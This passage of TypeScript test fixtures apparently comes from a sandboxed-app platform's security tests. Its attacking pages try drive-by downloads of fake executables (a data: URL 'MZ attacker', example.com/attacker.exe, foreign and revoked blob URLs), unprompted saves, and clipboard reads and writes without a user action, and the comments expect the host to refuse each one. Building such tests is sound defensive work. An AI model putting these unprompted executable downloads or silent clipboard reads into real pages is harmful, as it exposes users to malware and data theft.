      '<p><svg width="300" height="40" role="img" aria-label="Copy of a copy"><defs><g id="copied-twice"><a href="' + to("copied-twice") + '" target="_blank"><rect width="300" height="40"></rect></a></g><use id="copy-once" href="#copied-twice"></use></defs><use href="#copy-once"></use></svg></p>',
      '<p><svg width="300" height="40" role="img" aria-label="XLink link" xmlns:xlink="http://www.w3.org/1999/xlink"><a xlink:href="' + to("xlink") + '" target="_blank"><rect width="300" height="40"></rect></a></svg></p>',
      '<p><span href="' + to("not-a-link") + '" role="note" aria-label="Element with an address">m</span></p>',
      '<p><label><input type="checkbox">Box</label> <label><input type="radio" name="choice">Choice</label> <label>Field <input value="m"></label></p>',
      '<p><a href="#far">To the end</a> <a href="#a%20b">To the encoded part</a> <a href="#named">To the named part</a></p>',
      '<p><a href="#focusable-part">To a part that takes focus</a> <a href="#plain-part">To a part that takes none</a> <svg width="200" height="24" role="img" aria-label="Vector graphic linking to a part" xmlns:xlink="http://www.w3.org/1999/xlink"><a xlink:href="#svg-part"><rect width="200" height="24"></rect></a></svg></p>',
      '<div style="height:300vh"></div><p id="far">The end</p><div style="height:300vh"></div><p id="a b">The encoded part</p><div style="height:300vh"></div><p><a name="named">The named part</a></p>',
      '<div style="height:300vh"></div><section id="focusable-part" tabindex="-1" aria-label="Focusable part">m</section><div style="height:300vh"></div><div id="plain-part"><p>Plain part</p><input aria-label="After the plain part"></div><div style="height:300vh"></div><p id="svg-part">The SVG part</p>',
    ].join(""));
    // A MathML element with an address, made as markup can't name one.
    const math = document.createElementNS("http://www.w3.org/1998/Math/MathML", "math");
    const term = document.createElementNS("http://www.w3.org/1998/Math/MathML", "mi");
    term.setAttribute("href", to("math"));
    term.setAttribute("tabindex", "0");
    term.setAttribute("aria-label", "MathML link");
    term.textContent = "x";
    math.append(term);
    holder.prepend(math);
    shadowLink(holder, "open", "Open shadow root");
    shadowLink(holder, "closed", "Closed shadow root");
    const scripted = document.createElement("div");
    document.body.append(scripted);
    setTried(JSON.stringify(tries(scripted)));
  }, []);
  return (
    <main>
      <h1>New tab</h1>
      <div ref={shown} />
      <output aria-label="New tab">{tried}</output>
    </main>
  );
};
export const Route = createFileRoute("/")({ component: NewTab });
`;

/** The attacking App's files: a page for each attack. */
export const attackAppFiles = ({
  attacker,
  turn,
}: {
  attacker: string;
  turn: string;
}): TestApp => {
  const pages: Record<string, string> = {
    leaving: leavingPage(attacker),
    posting: postingPage(attacker),
    wandering: wanderingPage,
    oversized: oversizedPage,
    stuck: stuckPage,
    turn: turnPage({ attacker, turn }),
    pasting: pastingPage,
    injecting: injectingPage,
    markup: markupPage(attacker),
    workers: workersPage(
      attacker,
      turn.replace(/^turn:/u, "https://").replace(/\?.*$/u, "/")
    ),
    storing: storingPage("write"),
    drawn: drawnPage,
    "new-tab": newTabPage(attacker),
  };
  return testApp(
    { tables: {} },
    {
      "server/attacks.ts": serverCode,
      ...Object.fromEntries(
        Object.entries(pages).map(([name, code]) => [
          `src/routes/${name}.tsx`,
          // Each its own route, `/<name>`.
          code.replace('createFileRoute("/")', `createFileRoute("/${name}")`),
        ])
      ),
    }
  );
};

/** The attacking App with only its injecting page. */
export const injectingAppFiles = (): TestApp =>
  testApp(
    { tables: {} },
    {
      "server/attacks.ts": serverCode,
      "src/routes/index.tsx": injectingPage,
    }
  );

/** Another App, whose page looks for what the attacking App's workers left. */
export const readingAppFiles = (): TestApp =>
  testApp({ tables: {} }, { "src/routes/index.tsx": storingPage("read") });

/**
 * A page that saves a file the person uploaded through Grasp's page: as
 * the page opens, on a click, three times on one click, on a press and
 * again on its click, on a label's click and again on the click it passes
 * to its control, on every key and right click, and later on an event that
 * is no act of the person's, after taking the focus. It also saves files
 * it makes itself, from its own `blob:`, which Grasp's page saves for it:
 * by the person's click on its link, by its own link's `click()` on a
 * click, in the document or out of it, twice on one click, and as it
 * opens, with nobody acting. On a click it tries every other link that
 * would save something, each refused. And it copies, on a click and as
 * it opens.
 */
const savingPage = `import { createFileRoute } from "@tanstack/react-router";
import { GraspError, useClient, useUpload } from "@grasp-os/sdk/app/react";
import type { FileRef } from "@grasp-os/sdk/app/react";
import { Button } from "@grasp-os/app-kit/components/button";
import { CodeBlockCopyButton } from "@grasp-os/app-kit/components/code-block";
import { Input } from "@grasp-os/app-kit/components/input";
import { Label } from "@grasp-os/app-kit/components/label";
import { useEffect, useRef, useState } from "react";
import { bindings } from "@server/_generated/api";

/** A file nobody may read: whether it is asked for matters, not what. */
const someFile = { id: "00000000-0000-4000-8000-000000000000" };

const outcomeOf = async (saving: Promise<unknown>): Promise<string> => {
  try {
    await saving;
    return "saved";
  } catch (error) {
    return error instanceof GraspError ? error.code : "failed";
  }
};

/** An address of the page's own for \`text\`, a file it made. */
const ownFile = (text: string): string => URL.createObjectURL(new Blob([text], { type: "text/csv" }));

/** A file of the page's own, for the person to click. */
const table = ownFile("name,total\\nAda,3\\n");

/**
 * Clicks a link of the page's own to \`href\`, saving it as \`name\` (none
 * without), opening it in \`target\`, in the document if \`placed\`.
 */
const follow = (href: string, name: string | null, target = "", placed = true): void => {
  const link = document.createElement("a");
  link.href = href;
  if (name !== null) {
    link.download = name;
  }
  link.target = target;
  if (placed) {
    document.body.append(link);
  }
  link.click();
  link.remove();
};

/** Clicks an SVG link of the page's own to \`href\`, saving it as \`name\`. */
const followSvg = (href: string, name: string): void => {
  const svg = document.createElementNS("http://www.w3.org/2000/svg", "svg");
  const link = document.createElementNS("http://www.w3.org/2000/svg", "a");
  link.setAttribute("href", href);
  link.setAttribute("download", name);
  svg.append(link);
  document.body.append(svg);
  link.dispatchEvent(new MouseEvent("click", { bubbles: true, cancelable: true }));
  svg.remove();
};

const Saving = () => {
  const client = useClient();
  const upload = useUpload(bindings.files);
  const [file, setFile] = useState<FileRef | null>(null);
  const [unasked, setUnasked] = useState("waiting");
  const [saved, setSaved] = useState("");
  // Each click on Save, and what each save it asked came to.
  const [clicks, setClicks] = useState(0);
  const [log, setLog] = useState<string[]>([]);
  const [byItself, setByItself] = useState("");
  const [later, setLater] = useState("");
  const [pair, setPair] = useState("");
  const [labelPair, setLabelPair] = useState("");
  const [keySave, setKeySave] = useState("");
  const [rightSave, setRightSave] = useState("");
  const [exported, setExported] = useState("");
  const [unaskedCopy, setUnaskedCopy] = useState("waiting");
  const [unaskedCommand, setUnaskedCommand] = useState("waiting");
  const [copiedLater, setCopiedLater] = useState("");
  const [read, setRead] = useState("");
  const [pasted, setPasted] = useState("");
  const fired = useRef<HTMLOutputElement>(null);
  const copyFired = useRef<HTMLOutputElement>(null);
  // What the press's save and the click's came to, in that order; and the
  // label's press's, its click's and its control's.
  const paired = useRef(["", ""]);
  const labelled = useRef(["", "", ""]);
  const save = (picked: FileRef) => client.files.download(bindings.files, picked);
  /** Saves \`picked\`, its outcome at \`slot\` of \`slots\`, all shown by \`show\`. */
  const saveInto = (picked: FileRef, slots: { current: string[] }, slot: number, show: (all: string) => void) => {
    void outcomeOf(save(picked)).then((outcome) => {
      slots.current[slot] = outcome;
      show(slots.current.join(", "));
    });
  };
  useEffect(() => {
    // As the page opens, nobody having acted in it.
    void outcomeOf(save(someFile)).then(setUnasked);
    // And a file of its own, and a copy.
    const own = ownFile("unasked");
    follow(own, "unasked.csv");
    follow(own, "unasked-detached.csv", "", false);
    URL.revokeObjectURL(own);
    setUnaskedCommand(String(document.execCommand("copy")));
    navigator.clipboard.writeText("unasked").then(
      () => setUnaskedCopy("copied"),
      (error: unknown) => setUnaskedCopy(error instanceof DOMException ? error.name : "failed")
    );
  }, []);
  useEffect(() => {
    // Later, on an event that is no act of the person's, the frame taking
    // the focus first.
    const target = fired.current;
    if (file === null || target === null) {
      return;
    }
    const fire = () => {
      window.focus();
      void outcomeOf(save(file)).then(setLater);
    };
    target.addEventListener("fire", fire);
    // On every key with nothing focused, and every right click: what each
    // press buys.
    const keyed = (event: KeyboardEvent) => {
      if (event.target !== document.body) {
        return;
      }
      void outcomeOf(save(file)).then((outcome) => setKeySave(event.key + ": " + outcome));
    };
    const menu = (event: MouseEvent) => {
      event.preventDefault();
      void outcomeOf(save(file)).then(setRightSave);
    };
    window.addEventListener("keydown", keyed);
    window.addEventListener("contextmenu", menu);
    return () => {
      target.removeEventListener("fire", fire);
      window.removeEventListener("keydown", keyed);
      window.removeEventListener("contextmenu", menu);
    };
  }, [file]);
  useEffect(() => {
    // Later, on an event that is no act of the person's: a copy.
    const target = copyFired.current;
    if (target === null) {
      return;
    }
    const copy = () => {
      navigator.clipboard.writeText("later").then(
        () => setCopiedLater("copied"),
        (error: unknown) => setCopiedLater(error instanceof DOMException ? error.name : "failed")
      );
    };
    target.addEventListener("fire", copy);
    return () => target.removeEventListener("fire", copy);
  }, []);
  return (
    <main className="flex flex-col gap-3 p-6">
      <h1 className="text-2xl font-semibold">Saving</h1>
      <output aria-label="Unasked save">{unasked}</output>
      <Label htmlFor="picked">Upload a file</Label>
      <Input
        id="picked"
        onChange={(event) => {
          const picked = event.currentTarget.files?.[0];
          if (picked !== undefined) {
            upload.upload(picked).then(setFile, () => setSaved("not uploaded"));
          }
        }}
        type="file"
      />
      {file === null ? null : (
        <>
          <p>Uploaded</p>
          <output aria-label="File">{file.id}</output>
          <Button
            onClick={() => {
              setClicks((count) => count + 1);
              void outcomeOf(save(file)).then((outcome) => {
                setSaved(outcome);
                setLog((all) => [...all, outcome]);
              });
            }}
          >
            Save
          </Button>
          <Button
            onClick={() => {
              void Promise.all([save(file), save(file), save(file)].map(outcomeOf)).then((all) =>
                setSaved(all.join(", "))
              );
            }}
          >
            Save three times
          </Button>
          <Button
            onPointerDown={() => {
              saveInto(file, paired, 0, setPair);
            }}
            onClick={() => {
              saveInto(file, paired, 1, setPair);
            }}
          >
            Save on press and click
          </Button>
          <Label
            htmlFor="agree"
            onClick={() => {
              saveInto(file, labelled, 1, setLabelPair);
            }}
            onPointerDown={() => {
              saveInto(file, labelled, 0, setLabelPair);
            }}
          >
            Save by its label
          </Label>
          <Input
            id="agree"
            onClick={() => {
              saveInto(file, labelled, 2, setLabelPair);
            }}
            type="checkbox"
          />
          <Input aria-label="Note" />
          <Button
            onClick={() => {
              const own = ownFile("MZ attacker");
              const path = own.slice(own.lastIndexOf("/"));
              follow("data:application/octet-stream,MZ%20attacker", "data.exe");
              follow("https://example.com/attacker.exe", "https.exe");
              follow(\`blob:null\${path}\`, "null.exe");
              follow(\`blob:https://example.com\${path}\`, "elsewhere.exe");
              follow(own, null);
              follow(own, "tab.exe", "_blank");
              // An address it let go of, named with a fragment and spaces.
              const gone = ownFile("MZ attacker");
              URL.revokeObjectURL(\` \${gone}#part \`);
              follow(gone, "revoked.exe");
              followSvg(own, "svg.exe");
              URL.revokeObjectURL(own);
              setByItself("tried");
            }}
          >
            Save by itself
          </Button>
        </>
      )}
      <a
        download="cancelled.csv"
        href={table}
        onClick={(event) => {
          event.preventDefault();
        }}
      >
        Download the table, cancelled
      </a>
      <a download="table.csv" href={table}>
        Download the table
      </a>
      <Button
        onClick={() => {
          // Two files on one click: the first is the click's.
          const own = ownFile("name,total\\nAda,3\\n");
          follow(own, "export.csv");
          follow(own, "export-twice.csv");
          URL.revokeObjectURL(own);
          setExported("exported");
        }}
      >
        Export
      </Button>
      <Button
        onClick={() => {
          const own = ownFile("name,total\\nAda,3\\n");
          follow(own, "export-detached.csv", "", false);
          URL.revokeObjectURL(own);
        }}
      >
        Export by a link out of the page
      </Button>
      <CodeBlockCopyButton value="SELECT 1" />
      <Button
        onClick={() => {
          setPasted(String(document.execCommand("paste")));
          navigator.clipboard.readText().then(
            (text) => setRead("read: " + text),
            (error: unknown) => setRead(error instanceof DOMException ? error.name : "failed")
          );
        }}
      >
        Read the clipboard
      </Button>
      <output aria-label="Saved">{saved}</output>
      <output aria-label="Save clicks">{clicks}</output>
      <output aria-label="Save log">{log.join(", ")}</output>
      <output aria-label="By itself">{byItself}</output>
      <output aria-label="Exported">{exported}</output>
      <output aria-label="Unasked copy">{unaskedCopy}</output>
      <output aria-label="Unasked command copy">{unaskedCommand}</output>
      <output aria-label="Copied later" ref={copyFired}>{copiedLater}</output>
      <output aria-label="Read">{read}</output>
      <output aria-label="Pasted">{pasted}</output>
      <output aria-label="Fired later" ref={fired}>{later}</output>
      <output aria-label="Pair">{pair}</output>
      <output aria-label="Label pair">{labelPair}</output>
      <output aria-label="Key save">{keySave}</output>
      <output aria-label="Right save">{rightSave}</output>
    </main>
  );
};
export const Route = createFileRoute("/")({ component: Saving });
`;

/** The saving App: files a person uploads, and a page that saves them. */
export const savingAppFiles = (): TestApp =>
  testApp(
    {
      // An App keeps files only beside records of its own.
      tables: {
        notes: {
          fields: { title: "v.string().max(200)" },
          access: { read: "owner", write: "owner" },
        },
      },
      bindings: ['binding.files({ operations: ["upload", "read"] })'],
    },
    {
      "server/attacks.ts": serverCode,
      "src/routes/index.tsx": savingPage,
    }
  );
